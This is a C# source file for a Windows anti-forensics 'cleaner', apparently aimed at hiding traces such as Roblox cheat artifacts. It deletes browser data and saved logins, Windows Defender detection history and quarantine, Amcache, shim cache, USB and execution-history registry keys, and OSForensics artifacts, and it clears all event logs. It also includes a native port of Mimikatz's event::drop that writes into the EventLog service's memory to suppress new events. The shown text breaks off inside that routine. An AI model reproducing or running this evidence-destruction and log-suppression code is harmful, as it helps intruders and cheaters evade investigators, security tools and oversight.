// Cleaner.cs — Static library for ALL cleaning operations.
//
// Return values: true = ran (partial deletes expected); false = catastrophic failure.
// Every operation logs to the live console window via Logger (colored, timestamped).

using Microsoft.Win32;
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Diagnostics.Eventing.Reader;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Net.Http;
using System.IO.Compression;
using System.Text;
using System.Threading;
using System.Threading.Tasks;

namespace Cleaner_Project
{
    public static class Cleaner
    {
        // Shell API — clears the system-wide Recent Documents list when called with (0, IntPtr.Zero)
        [DllImport("shell32.dll")]
        private static extern void SHAddToRecentDocs(uint uFlags, IntPtr pv);

        // ── Service Control Manager ──────────────────────────────────────────────
        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Auto)]
        private static extern IntPtr OpenSCManager(string machineName, string databaseName, uint dwAccess);
        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Auto)]
        private static extern IntPtr OpenService(IntPtr hSCManager, string lpServiceName, uint dwDesiredAccess);
        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool QueryServiceStatusEx(IntPtr hService, int infoLevel, IntPtr lpBuffer, uint cbBufSize, out uint pcbBytesNeeded);
        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool CloseServiceHandle(IntPtr hSCObject);

        [StructLayout(LayoutKind.Sequential)]
        private struct SERVICE_STATUS_PROCESS
        {
            public uint dwServiceType, dwCurrentState, dwControlsAccepted;
            public uint dwWin32ExitCode, dwServiceSpecificExitCode, dwCheckPoint, dwWaitHint;
            public uint dwProcessId, dwServiceFlags;
        }

        // ── Process memory ───────────────────────────────────────────────────────
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, uint dwProcessId);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer, int nSize, out IntPtr lpNumberOfBytesRead);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool VirtualProtectEx(IntPtr hProcess, IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpAddress, byte[] lpBuffer, int nSize, out IntPtr lpNumberOfBytesWritten);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr hObject);

        private const int MOVEFILE_DELAY_UNTIL_REBOOT = 0x4;
        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern bool MoveFileEx(string lpExistingFileName, string lpNewFileName, int dwFlags);

        // ── PSAPI ────────────────────────────────────────────────────────────────
        [DllImport("psapi.dll", SetLastError = true)]
        private static extern bool EnumProcessModules(IntPtr hProcess, [Out] IntPtr[] lphModule, uint cb, out uint lpcbNeeded);
        [DllImport("psapi.dll", CharSet = CharSet.Auto)]
        private static extern uint GetModuleFileNameEx(IntPtr hProcess, IntPtr hModule, StringBuilder lpFilename, uint nSize);
        [StructLayout(LayoutKind.Sequential)]
        private struct MODULEINFO { public IntPtr lpBaseOfDll; public uint SizeOfImage; public IntPtr EntryPoint; }
        [DllImport("psapi.dll", SetLastError = true)]
        private static extern bool GetModuleInformation(IntPtr hProcess, IntPtr hModule, out MODULEINFO lpmodinfo, uint cb);
        // ════════════════════════════════════════════════════════════════════════
        // SYSTEM — File / Folder
        // ════════════════════════════════════════════════════════════════════════

        public static bool CleanTempFiles()
        {
            DeleteDirFiles(@"C:\Windows\Temp");
            DeleteDirFiles(Path.GetTempPath());
            return true;
        }

        public static bool CleanPrefetch()
        {
            DeleteDirFiles(@"C:\Windows\Prefetch");
            return true;
        }

        public static bool CleanCrashDumps()
        {
            try
            {
                string path = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                    "CrashDumps");
                DeleteDirFiles(path);
                return true;
            }
            catch { return false; }
        }

        public static bool CleanRecentDocs()
        {
            try { SHAddToRecentDocs(0, IntPtr.Zero); Logger.File("SHELL  RecentDocs cleared via SHAddToRecentDocs"); } catch { }
            DeleteDirFiles(Environment.ExpandEnvironmentVariables(
                @"%AppData%\Microsoft\Windows\Recent\AutomaticDestinations"));
            DeleteDirFiles(Environment.ExpandEnvironmentVariables(
                @"%AppData%\Microsoft\Windows\Recent\CustomDestinations"));
            return true;
        }

        public static bool CleanAutoDestinations()
        {
            string path = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                @"Microsoft\Windows\Recent\AutomaticDestinations");
            DeleteDirFiles(path);
            return true;
        }

        public static bool CleanJumpList()
        {
            CleanAutoDestinations();
            DeleteDirFiles(Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.Recent),
                "CustomDestinations"));
            return true;
        }

        public static bool CleanBrowserCache()
        {
            KillBrowserProcesses();
            RunCmd("/c rundll32.exe InetCpl.cpl,ClearMyTracksByProcess 1",  "InetCpl cache");
            RunCmd("/c rundll32.exe InetCpl.cpl,ClearMyTracksByProcess 16", "InetCpl cookies");

            // Chromium-family cache directories (Chrome/Edge/Brave/Opera/Vivaldi/etc.)
            foreach (var profile in EnumerateChromiumProfiles())
            {
                DeleteIfExists(Path.Combine(profile, "Cache"));
                DeleteIfExists(Path.Combine(profile, "Code Cache"));
                DeleteIfExists(Path.Combine(profile, "GPUCache"));
                DeleteIfExists(Path.Combine(profile, "Service Worker", "CacheStorage"));
                DeleteIfExists(Path.Combine(profile, "GrShaderCache"));
                DeleteIfExists(Path.Combine(profile, "DawnWebGPUCache"));
            }

            // Firefox caches
            foreach (var ff in EnumerateFirefoxProfiles())
            {
                DeleteIfExists(Path.Combine(ff, "cache2"));
                DeleteIfExists(Path.Combine(ff, "startupCache"));
                DeleteIfExists(Path.Combine(ff, "thumbnails"));
            }
            return true;
        }

        public static bool CleanBrowserData()
        {
            KillBrowserProcesses();

            // Clear common data artifacts across all detected Chromium profiles.
            foreach (var profile in EnumerateChromiumProfiles())
            {
                foreach (var name in new[]
                {
                    "History", "History-journal", "Visited Links",
                    "Top Sites", "Top Sites-journal",
                    "Web Data", "Web Data-journal",
                    "Login Data", "Login Data For Account", "Login Data-journal",
                    "Cookies", "Cookies-journal",
                    "Favicons", "Favicons-journal",
                    "Network Persistent State",
                    "Current Session", "Current Tabs", "Last Session", "Last Tabs",
                    "Shortcuts", "Shortcuts-journal",
                })
                    DeleteIfExists(Path.Combine(profile, name));

                DeleteIfExists(Path.Combine(profile, "Sessions"));
                DeleteIfExists(Path.Combine(profile, "Local Storage"));
                DeleteIfExists(Path.Combine(profile, "Session Storage"));
                DeleteIfExists(Path.Combine(profile, "IndexedDB"));
            }

            // Firefox profile artifacts.
            foreach (var ff in EnumerateFirefoxProfiles())
            {
                foreach (var name in new[]
                {
                    "places.sqlite", "places.sqlite-wal", "places.sqlite-shm",
                    "formhistory.sqlite", "formhistory.sqlite-wal", "formhistory.sqlite-shm",
                    "cookies.sqlite", "cookies.sqlite-wal", "cookies.sqlite-shm",
                    "favicons.sqlite", "favicons.sqlite-wal", "favicons.sqlite-shm",
                    "sessionstore.jsonlz4", "sessionCheckpoints.json",
                })
                    DeleteIfExists(Path.Combine(ff, name));
            }
            return true;
        }

        public static bool CleanBrowserHistory()
        {
            KillBrowserProcesses();

            foreach (var profile in EnumerateChromiumProfiles())
            {
                DeleteIfExists(Path.Combine(profile, "History"));
                DeleteIfExists(Path.Combine(profile, "History-journal"));
                DeleteIfExists(Path.Combine(profile, "Visited Links"));
                DeleteIfExists(Path.Combine(profile, "Top Sites"));
                DeleteIfExists(Path.Combine(profile, "Top Sites-journal"));
                DeleteIfExists(Path.Combine(profile, "Web Data"));
                DeleteIfExists(Path.Combine(profile, "Web Data-journal"));
            }

            foreach (var ff in EnumerateFirefoxProfiles())
            {
                DeleteIfExists(Path.Combine(ff, "places.sqlite"));
                DeleteIfExists(Path.Combine(ff, "places.sqlite-wal"));
                DeleteIfExists(Path.Combine(ff, "places.sqlite-shm"));
                DeleteIfExists(Path.Combine(ff, "formhistory.sqlite"));
                DeleteIfExists(Path.Combine(ff, "formhistory.sqlite-wal"));
                DeleteIfExists(Path.Combine(ff, "formhistory.sqlite-shm"));
            }
            return true;
        }

        private static readonly string[] BrowserProcessNames =
        {
            "chrome", "msedge", "firefox", "brave",
            "opera", "opera_gx", "vivaldi", "yandex",
            "waterfox", "librewolf"
        };

        private static void KillBrowserProcesses()
        {
            foreach (string name in BrowserProcessNames)
                foreach (var p in Process.GetProcessesByName(name))
                    try { p.Kill(); Logger.File("KILL   " + name + ".exe (pid=" + p.Id + ")"); } catch { }
        }

        private static IEnumerable<string> EnumerateChromiumProfiles()
        {
            var local   = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            var roaming = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);

            var roots = new[]
            {
                Path.Combine(local,   @"Google\Chrome\User Data"),
                Path.Combine(local,   @"Microsoft\Edge\User Data"),
                Path.Combine(local,   @"BraveSoftware\Brave-Browser\User Data"),
                Path.Combine(local,   @"Vivaldi\User Data"),
                Path.Combine(local,   @"Yandex\YandexBrowser\User Data"),
                Path.Combine(roaming, @"Opera Software\Opera Stable"),
                Path.Combine(roaming, @"Opera Software\Opera GX Stable"),
            };

            var result = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            foreach (var root in roots)
            {
                if (!Directory.Exists(root)) continue;

                // Opera roots are profile dirs themselves.
                if (root.EndsWith("Opera Stable", StringComparison.OrdinalIgnoreCase) ||
                    root.EndsWith("Opera GX Stable", StringComparison.OrdinalIgnoreCase))
                {
                    result.Add(root);
                    continue;
                }

                var direct = Path.Combine(root, "Default");
                if (Directory.Exists(direct)) result.Add(direct);

                try
                {
                    foreach (var dir in Directory.GetDirectories(root, "Profile *"))
                        result.Add(dir);
                }
                catch { }
            }

            return result;
        }

        private static IEnumerable<string> EnumerateFirefoxProfiles()
        {
            var roaming = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            var root = Path.Combine(roaming, @"Mozilla\Firefox\Profiles");
            if (!Directory.Exists(root)) return Enumerable.Empty<string>();
            try { return Directory.GetDirectories(root); }
            catch { return Enumerable.Empty<string>(); }
        }

        public static bool CleanSteam()
        {
            DeleteDirFiles(@"C:\Program Files (x86)\Steam\config");
            return true;
        }

        public static bool CleanDefender()
        {
            // Paths (mirror the PowerShell reference script)
            string defBase  = @"C:\ProgramData\Microsoft\Windows Defender";
            string service  = defBase + @"\Scans\History\Service"; // detection history
            string quarant  = defBase + @"\Quarantine";            // quarantined items
            string mpDb     = defBase + @"\Scans\mpenginedb.db";   // CFA blocks (+ -journal/-shm/-wal)
            string scansHst = defBase + @"\Scans\History";         // entire history tree

            // ── Phase 1: direct deletion ───────────────────────────────────────
            // MsMpEng.exe holds a subset of these; we delete what we can right now.
            Logger.File("DEF    Phase 1 — direct deletion");
            DeleteRecursive(service);
            DeleteRecursive(quarant);
            foreach (var f in new[] { mpDb, mpDb + "-journal", mpDb + "-shm", mpDb + "-wal" })
                if (File.Exists(f))
                    try   { File.Delete(f); Logger.File("DEL    " + f); }
                    catch { Logger.File("SKIP   " + f + " (locked)"); }

            if (Directory.Exists(scansHst))
            {
                foreach (var f in Directory.GetFiles(scansHst, "*", SearchOption.AllDirectories))
                    try   { File.Delete(f); Logger.File("DEL    " + f); }
                    catch { Logger.File("SKIP   " + f + " (locked)"); }
            }

            // ── Phase 2: same strategy as Amcache — retries, ACL, reboot delete (no schtasks/bat) ──
            Logger.File("DEF    Phase 2 — reboot fallback (MoveFileEx) for leftovers");
            bool ok = true;
            foreach (var f in new[] { mpDb, mpDb + "-journal", mpDb + "-shm", mpDb + "-wal" })
            {
                if (!DeleteSingleFileWithRebootFallback(f))
                    ok = false;
            }
            if (!DeleteDirectoryWithRebootFallback(quarant))
                ok = false;
            // History\Service is under Scans\History; one tree wipe covers both.
            if (!DeleteDirectoryWithRebootFallback(scansHst))
                ok = false;
            return ok;
        }

        public static bool CleanNvidiats()
        {
            return DeleteSingleFile(@"C:\ProgramData\NVIDIA Corporation\Drs\nvAppTimestamps");
        }

        public static bool CleanAmcache()
        {
            const string path = @"C:\Windows\AppCompat\Programs\Amcache.hve";
            // Drop appcompat caches so fewer handles stay open on the hive file.
            RunCmd("/c rundll32.exe kernel32.dll,BaseFlushAppcompatCache", "FlushAppcompatCache");
            RunCmd("/c rundll32.exe apphelp.dll,ShimFlushCache", "ShimFlushCache");
            Thread.Sleep(300);
            return DeleteSingleFileWithRebootFallback(path);
        }

        public static bool CleanRecentFileCache()
        {
            return DeleteSingleFile(@"C:\Windows\AppCompat\Programs\RecentFileCache.bcf");
        }

        public static bool CleanThumbnailCache()
        {
            string dir = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                @"Microsoft\Windows\Explorer");
            if (!Directory.Exists(dir)) return true;
            bool anyFailed = false;
            foreach (var f in Directory.GetFiles(dir, "*thumbcache*"))
            {
                try { File.Delete(f); Logger.File("DEL    " + f); }
                catch { Logger.File("SKIP   " + f + " (locked)"); anyFailed = true; }
            }
            return !anyFailed;
        }

        public static bool CleanIconCache()
        {
            return DeleteSingleFile(Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                "IconCache.db"));
        }

        public static bool CleanTimeline()
        {
            return DeleteSingleFile(Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                @"ConnectedDevicesPlatform\L.\ActivitiesCache.db"));
        }

        public static bool CleanWindowsSearch()
        {
            return DeleteSingleFile(Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                @"Microsoft\Windows\Search\Data\Applications\Windows\edb.chk"));
        }

        public static bool CleanRac()
        {
            DeleteDirFiles(@"C:\ProgramData\Microsoft\RAC\PublishedData");
            return true;
        }

        public static bool CleanWmiLogs()
        {
            DeleteDirFiles(@"C:\Windows\System32\LogFiles\WMI", "*.log");
            return true;
        }

        public static bool CleanEtlLogs()
        {
            foreach (var dir in new[] {
                @"C:\Windows\System32\WDI\LogFiles",
                @"C:\Windows\System32\LogFiles\WMI",
                @"C:\Windows\Logs\WindowsUpdate",
            }) DeleteDirFiles(dir, "*.etl");
            return true;
        }

        public static bool CleanAutoLoggerEtl()
        {
            DeleteDirFiles(@"C:\ProgramData\Microsoft\Diagnosis\ETLLogs\AutoLogger", "*.etl");
            return true;
        }

        public static bool CleanNirsoftLogs()
        {
            string appData  = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            string localApp = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string temp     = Path.GetTempPath();

            foreach (var folder in new[] {
                Path.Combine(appData,  "NirSoft"),
                Path.Combine(localApp, "NirSoft"),
                temp,
            })
            {
                if (!Directory.Exists(folder)) continue;
                foreach (var ext in new[] { "*.cfg", "*.txt", "*.dat" })
                    DeleteDirFiles(folder, ext);
            }
            return true;
        }

        public static bool CleanOsForensicsLogs()
        {
            string common   = Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData);
            string appData  = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            string localApp = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string profile  = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);

            foreach (var p in new[] {
                Path.Combine(common,   @"PassMark\OSForensics\CaseData"),
                Path.Combine(common,   @"PassMark\OSForensics\Reports"),
                Path.Combine(common,   @"PassMark\OSForensics\Registry"),
                Path.Combine(profile,  @"Documents\OSForensics"),
                Path.Combine(localApp, @"PassMark\OSForensics"),
                Path.Combine(appData,  @"PassMark\OSForensics"),
            }) DeleteIfExists(p);

            RunCmd(@"/c reg delete HKCU\Software\PassMark\OSForensics /f", "HKCU OSForensics");
            RunCmd(@"/c reg delete HKLM\Software\PassMark\OSForensics /f", "HKLM OSForensics");
            return true;
        }

        // ════════════════════════════════════════════════════════════════════════
        // REGISTRY
        // ════════════════════════════════════════════════════════════════════════

        public static bool CleanRegistry()
        {
            DeleteRegSubKey(Registry.CurrentUser, @"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs");
            DeleteRegSubKey(Registry.CurrentUser, @"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32");
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\BagMRU");
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\MuiCache");
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Microsoft\Windows\Shell");
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths");
            try { SHAddToRecentDocs(0, IntPtr.Zero); Logger.Reg("SHELL  RecentDocs cleared via SHAddToRecentDocs"); } catch { }
            return true;
        }

        /// <summary>Removes known Roblox-cheat registry artifacts (separate from general registry cleaning).</summary>
        public static bool CleanRobloxRegistryArtifacts()
        {
            CleanRobloxCheatRegistryArtifacts();
            return true;
        }

        public static bool CleanUserAssist()
        {
            DeleteRegValues(Registry.CurrentUser, @"Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}");
            DeleteRegValues(Registry.CurrentUser, @"Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\{F4E57C4B-2036-45F0-A9AB-443BCFE33D9F}");
            return true;
        }

        public static bool CleanExtendedRegistry()
        {
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}");
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Compatibility Assistant\Store");
            DeleteRegSubKey(Registry.CurrentUser, @"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs");
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\BagMRU");
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\MuiCache");
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Microsoft\Windows\Shell");
            DeleteRegSubKey(Registry.CurrentUser, @"SOFTWARE\WinRAR\ArcHistory");
            DeleteRegSubKey(Registry.CurrentUser, @"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\FeatureUsage\AppSwitched");
            DeleteRegSubKey(Registry.CurrentUser, @"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\FeatureUsage\ShowJumpView");
            try { Registry.CurrentUser.DeleteSubKey(@"Software\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\OpenSavePidlMRU",   false); Logger.Reg("DEL    HKCU\\...\\OpenSavePidlMRU");   } catch { }
            try { Registry.CurrentUser.DeleteSubKey(@"Software\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\LastVisitedPidlMRU", false); Logger.Reg("DEL    HKCU\\...\\LastVisitedPidlMRU"); } catch { }
            try { Registry.CurrentUser.DeleteSubKey(@"Software\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\CIDSizeMRU",         false); Logger.Reg("DEL    HKCU\\...\\CIDSizeMRU");         } catch { }
            DeleteRegSubKey(Registry.CurrentUser,  @"Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths");
            DeleteRegSubKey(Registry.LocalMachine, @"Software\Clients\StartMenuInternet");
            ClearBamUserSettingsValuesForSidSuffix("1001");
            return true;
        }

        public static bool CleanShellBags()
        {
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Microsoft\Windows\Shell\Bags");
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Microsoft\Windows\Shell\BagMRU");
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Microsoft\Windows\ShellNoRoam");
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\Bags");
            return true;
        }

        public static bool CleanMoreRegistry()
        {
            CleanExtendedRegistry();
            DeleteRegSubKey(Registry.CurrentUser, @"Software\Microsoft\Windows\CurrentVersion\Uninstall");
            return true;
        }

        public static bool CleanMruAll()
        {
            foreach (var path in new[] {
                @"Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs",
                @"Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU",
                @"Software\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\LastVisitedPidlMRU",
                @"Software\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\OpenSavePidlMRU",
            }) DeleteRegValues(Registry.CurrentUser, path);
            return true;
        }

        public static bool CleanRunMru()
        {
            DeleteRegValues(Registry.CurrentUser,
                @"Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU");
            return true;
        }

        public static bool CleanFormHistory() { return CleanMruAll(); }

        public static bool CleanInstalledPrograms()
        {
            bool ok = true;
            foreach (var path in new[] {
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
                @"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall",
            })
            {
                try
                {
                    using (RegistryKey key = Registry.LocalMachine.OpenSubKey(path, true))
                    {
                        if (key == null) continue;
                        foreach (string sub in key.GetSubKeyNames())
                        {
                            try { key.DeleteSubKeyTree(sub, false); Logger.Reg("DEL    HKLM\\" + path + "\\" + sub); }
                            catch { ok = false; }
                        }
                    }
                }
                catch { ok = false; }
            }
            return ok;
        }

        public static bool CleanUsbHistory()
        {
            bool ok = true;
            foreach (var path in new[] {
                @"SYSTEM\CurrentControlSet\Enum\USB",
                @"SYSTEM\CurrentControlSet\Enum\USBSTOR",
            })
            {
                try
                {
                    using (RegistryKey key = Registry.LocalMachine.OpenSubKey(path, true))
                    {
                        if (key == null) continue;
                        foreach (var sub in key.GetSubKeyNames())
                        {
                            try { key.DeleteSubKeyTree(sub); Logger.Reg("DEL    HKLM\\" + path + "\\" + sub); }
                            catch { ok = false; }
                        }
                    }
                }
                catch { ok = false; }
            }
            return ok;
        }

        public static bool CleanUsbKeys()
        {
            bool ok = true;
            foreach (var path in new[] {
                @"SYSTEM\CurrentControlSet\Enum\USBSTOR",
                @"SYSTEM\CurrentControlSet\Enum\USB",
                @"SYSTEM\CurrentControlSet\Services\USBSTOR",
                @"SOFTWARE\Microsoft\Windows Portable Devices\Devices",
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\MountPoints2",
            })
            {
                try
                {
                    using (RegistryKey key = Registry.LocalMachine.OpenSubKey(path, true))
                    {
                        if (key == null) continue;
                        foreach (var sub in key.GetSubKeyNames())
                        {
                            try { key.DeleteSubKeyTree(sub); Logger.Reg("DEL    HKLM\\" + path + "\\" + sub); }
                            catch { ok = false; }
                        }
                    }
                }
                catch { ok = false; }
            }
            return ok;
        }

        public static bool CleanAppHistory()
        {
            foreach (var path in new[] {
                @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tasks",
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\OpenSavePidlMRU",
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs",
            })
            {
                try
                {
                    using (RegistryKey key = Registry.CurrentUser.OpenSubKey(path, true))
                    {
                        if (key == null) continue;
                        foreach (var sub in key.GetSubKeyNames())
                        {
                            try { key.DeleteSubKeyTree(sub); Logger.Reg("DEL    HKCU\\" + path + "\\" + sub); }
                            catch { }
                        }
                    }
                }
                catch { }
            }
            return true;
        }

        public static bool CleanShimCache()
        {
            try
            {
                using (RegistryKey key = Registry.LocalMachine.OpenSubKey(
                    @"SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache", true))
                {
                    if (key != null)
                    {
                        key.DeleteValue("AppCompatCache", false);
                        Logger.Reg("DEL    HKLM\\...\\AppCompatCache");
                    }
                }
            }
            catch { return false; }

            RunCmd("/c rundll32.exe kernel32.dll,BaseFlushAppcompatCache", "FlushAppcompatCache");
            RunCmd("/c rundll32.exe apphelp.dll,ShimFlushCache",          "ShimFlushCache");
            return true;
        }

        public static bool CleanAppCompatFlags()
        {
            DeleteRegValues(Registry.CurrentUser,
                @"Software\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Compatibility Assistant\Store");
            return true;
        }

        public static bool CleanIeUrls()
        {
            DeleteRegValues(Registry.CurrentUser,
                @"Software\Microsoft\Internet Explorer\TypedURLs");
            return true;
        }

        public static bool CleanSpp()
        {
            try
            {
                using (RegistryKey key = Registry.LocalMachine.OpenSubKey(
                    @"Software\Microsoft\Windows NT\CurrentVersion\SoftwareProtectionPlatform", true))
                {
                    if (key == null) return true;
                    foreach (var name in key.GetValueNames())
                    {
                        if (name.Contains("ID") || name.Contains("GUID"))
                        {
                            try { key.DeleteValue(name); Logger.Reg("DEL    SPP value: " + name); }
                            catch { }
                        }
                    }
                }
                return true;
            }
            catch { return false; }
        }

        public static bool CleanNvidiaRegistry()
        {
            foreach (var path in new[] {
                @"SOFTWARE\NVIDIA Corporation",
                @"SOFTWARE\Wow6432Node\NVIDIA Corporation",
            })
            {
                try
                {
                    using (RegistryKey key = Registry.LocalMachine.OpenSubKey(path, true))
                    {
                        if (key != null) Logger.Reg("STUB   HKLM\\" + path + " (no-op)");
                    }
                }
                catch { }
            }
            return true;
        }

        // ════════════════════════════════════════════════════════════════════════
        // EVENT LOGS
        // ════════════════════════════════════════════════════════════════════════

        public static async Task<bool> CleanEventLogsAsync()
        {
            try
            {
                var names = await Task.Run(() =>
                    EventLogSession.GlobalSession.GetLogNames().Distinct(StringComparer.OrdinalIgnoreCase).ToList());

                int total = names.Count;
                int cleared = 0, skipped = 0;
                var skipSamples = new List<string>();
                object sampleLock = new object();

                await Task.WhenAll(names.Select(name => Task.Run(() =>
                {
                    try
                    {
                        using (var session = new EventLogSession())
                            session.ClearLog(name);
                        Interlocked.Increment(ref cleared);
                    }
                    catch
                    {
                        Interlocked.Increment(ref skipped);
                        lock (sampleLock)
                        {
                            if (skipSamples.Count < 5) skipSamples.Add(name);
                        }
                    }
                })));

                Logger.File("EVTLOG summary: cleared " + cleared + "/" + total + ", skipped " + skipped);
                if (skipSamples.Count > 0)
                    Logger.File("EVTLOG skipped sample: " + string.Join(", ", skipSamples));
                return true;
            }
            catch { return false; }
        }

        /// <summary>
        /// Natively patches the EventLog service (wevtsvc.dll) in-memory to suppress
        /// new event writes — equivalent to Mimikatz's event::drop, implemented
        /// directly via P/Invoke from the kuhl_m_event.c byte-pattern table.
        /// No external binary required.
        /// </summary>
        public static async Task<bool> RunMimikatzEventDropAsync()
        {
            bool patched = await Task.Run(() => NativePatchEventLogDrop()).ConfigureAwait(false);
            if (patched)
            {
                // Patch is now active — sweep any residual events (including LSA-routed
                // Event 1102 "Log clear") that were written before or during the patch.
                // New events won't be written while the patch is held in memory.
                Logger.File("EVTPATCH  Sweeping residual events after patch...");
                await CleanEventLogsAsync().ConfigureAwait(false);
                Logger.Ok("EVTPATCH  Residual events cleared");
            }
            return patched;
        }

        [Obsolete("Parameter is ignored. Use RunMimikatzEventDropAsync() instead.")]
        public static Task<bool> RunMimikatzEventDropAsync(string _) => RunMimikatzEventDropAsync();

        // ── Native event::drop implementation ───────────────────────────────────

        private static bool NativePatchEventLogDrop()
        {
            try
            {
                // 1. Resolve EventLog service PID
                uint pid = GetServicePid("EventLog");
                if (pid == 0) { Logger.Fail("EVTPATCH  Could not resolve EventLog service PID"); return false; }
                Logger.File("EVTPATCH  EventLog PID = " + pid);

                int build = GetRealOsBuild();
                Logger.File("EVTPATCH  Build = " + build);

                // 2. Open the service host process
                const uint VM_RWX = 0x0010 | 0x0020 | 0x0008 | 0x0400;
                IntPtr hProc = OpenProcess(VM_RWX, false, pid);
                if (hProc == IntPtr.Zero) { Logger.Fail("EVTPATCH  OpenProcess failed: " + Marshal.GetLastWin32Error()); return false; }
                try
                {
                    // 3. Find wevtsvc.dll
                    IntPtr modBase = FindModuleInProcess(hProc, "wevtsvc.dll", out uint modSize);
                    if (modBase == IntPtr.Zero) { Logger.Fail("EVTPATCH  wevtsvc.dll not found in EventLog process"); return false; }
                    Logger.File(string.Format("EVTPATCH  wevtsvc.dll @ 0x{0:X}  size={1}", modBase.ToInt64(), modSize));

                    // 4. Read DLL image
                    byte[] image = new byte[modSize];
                    if (!ReadProcessMemory(hProc, modBase, image, (int)modSize, out _))
                    { Logger.Fail("EVTPATCH  ReadProcessMemory failed: " + Marshal.GetLastWin32Error()); return false; }

                    // ── Phase 1: Mimikatz-style known-pattern scan ──────────────────────────
                    // Patterns are 20–38 bytes long (false-positive probability ≈ 0).
                    // Mimikatz does NOT use boundary checks or live verification for these —
                    // neither do we. Build-matched pattern is tried first; all others follow.
                    const uint PAGE_EXECUTE_READWRITE = 0x40;

                     // Build ordered candidate list: build-matched first, then all others.
                    // Each entry carries a 'trusted' flag:
                    //   trusted=true  → original Mimikatz table (Vista–2004); patch directly.
                    //   trusted=false → pattern we added for Server 2022 / Win11 24H2;
                    //                   must verify because the prologue may match other functions.
                    var orderedPatterns = new List<(byte[] pat, bool trusted)>();
                    var (primaryPat, primaryTrusted) = ChooseEventPattern(build);
                    if (primaryPat != null) orderedPatterns.Add((primaryPat, primaryTrusted));
                    foreach (var entry in AllEventPatterns())
                        if (!orderedPatterns.Any(x => x.pat.SequenceEqual(entry.pat)))
                            orderedPatterns.Add(entry);

